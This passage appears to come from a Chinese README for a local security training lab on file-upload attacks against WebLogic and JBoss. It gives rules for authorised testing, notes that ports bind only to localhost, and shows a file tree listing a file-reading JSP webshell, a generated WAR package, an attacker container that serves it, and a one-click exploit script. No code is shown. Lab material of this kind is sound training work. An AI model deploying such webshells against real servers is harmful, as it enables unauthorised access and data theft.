- 授权内也要守规矩：不碰范围外数据、发现影响业务立即停并报告、清理测试痕迹

本靶场所有端口只绑 `127.0.0.1`，不对局域网暴露，仅限本地练习。

## 文件结构

```
middleware-upload/
├── compose.yml              三服务编排（WebLogic / JBoss / attacker）
├── up.sh setup.sh           启动 / 生成 war 包 + 等就绪
├── flags/                   两个 flag 文件
├── www/
│   ├── shell.jsp            读文件 webshell 源码
│   └── shell.war            setup.sh 现场生成的 war 包
├── attacker/Dockerfile      python http.server 托管 war
└── poc/exploit.py           纯标准库一键 PoC
```
